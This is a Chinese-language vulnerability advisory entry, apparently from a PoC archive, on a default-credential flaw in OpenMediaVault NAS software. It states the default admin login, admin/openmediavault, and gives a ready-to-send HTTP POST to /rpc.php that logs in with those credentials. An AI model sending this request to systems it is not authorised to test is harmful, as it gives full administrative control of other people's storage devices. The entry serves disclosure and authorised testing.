---
title: OpenMediaVault /rpc.php 默认口令漏洞
cve: ''
severity: 严重
type: 默认口令
vendor: openmediavault
product: OpenMediaVault
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/ghaQBmHChSPS2nglbxPdNmG7-LaGdoqdyTiiepl4ClpLpsepIBGJ3D7zRX6RbMGKTwZc7yl_skdd2zh03ZOXrOQIuXdo
references:
- https://security.zone.ci/aliyun/ali_nvd/190391.html
- https://www.obrela.com/advisory/openmediavault-remote-code-execution-rce-vulnerability/
- https://www.rapid7.com/db/modules/exploit/unix/webapp/openmediavault_rpc_rce/
- https://vuldb.com/vuln/71637
- https://nvd.nist.gov/vuln/detail/CVE-2020-26124
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/unix/webapp/openmediavault_rpc_rce.rb
- https://avd.aliyun.com/detail?id=AVD-2020-26124
- https://cve.imfht.com/analysis-public/CVE-2013-3632
- https://xbz0n.sh/blog/CVE-2025-50674
- https://avd.aliyun.com/product?prod=openmediavault
---

# OpenMediaVault /rpc.php 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ghaQBmHChSPS2nglbxPdNmG7-LaGdoqdyTiiepl4ClpLpsepIBGJ3D7zRX6RbMGKTwZc7yl_skdd2zh03ZOXrOQIuXdo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：默认口令
- **影响产品**：OpenMediaVault
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

OpenMediaVault 是基于 Debian Linux 的下一代网络附加存储（NAS）解决方案。它包含了 SSH、（S）FTP、SMB/CIFS、RSync 等多种服务，随时可用。得益于框架的模块化设计，可以通过插件进行增强。OpenMediaVault 主要设计用于小型办公室或家庭办公室，但并不限于这些场景。它是一种简单易用的开箱即用解决方案，允许每个人都无需深入了解即可安装和管理网络附加存储。OpenMediaVault存在默认管理账户&nbsp;admin/openmediavault。攻击者可通过默认口令漏洞控制整个平台，使用管理员权限操作核心的功能。

## PoC

```http
POST /rpc.php HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 111
User-Agent: Mozilla/5.0 (ZZ; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0
Accept-Encoding: gzip
Connection: close

{"service":"Session","method":"login","params":{"username":"admin","password":"openmediavault"},"options":null}
```

独立文件：[`pocs/2026/2026_openmediavault-rpc-php-默认口令漏洞.http`](../../pocs/2026/2026_openmediavault-rpc-php-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://security.zone.ci/aliyun/ali_nvd/190391.html
- https://www.obrela.com/advisory/openmediavault-remote-code-execution-rce-vulnerability/
- https://www.rapid7.com/db/modules/exploit/unix/webapp/openmediavault_rpc_rce/
- https://vuldb.com/vuln/71637
- https://nvd.nist.gov/vuln/detail/CVE-2020-26124
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/unix/webapp/openmediavault_rpc_rce.rb
- https://avd.aliyun.com/detail?id=AVD-2020-26124
- https://cve.imfht.com/analysis-public/CVE-2013-3632
- https://xbz0n.sh/blog/CVE-2025-50674
- https://avd.aliyun.com/product?prod=openmediavault
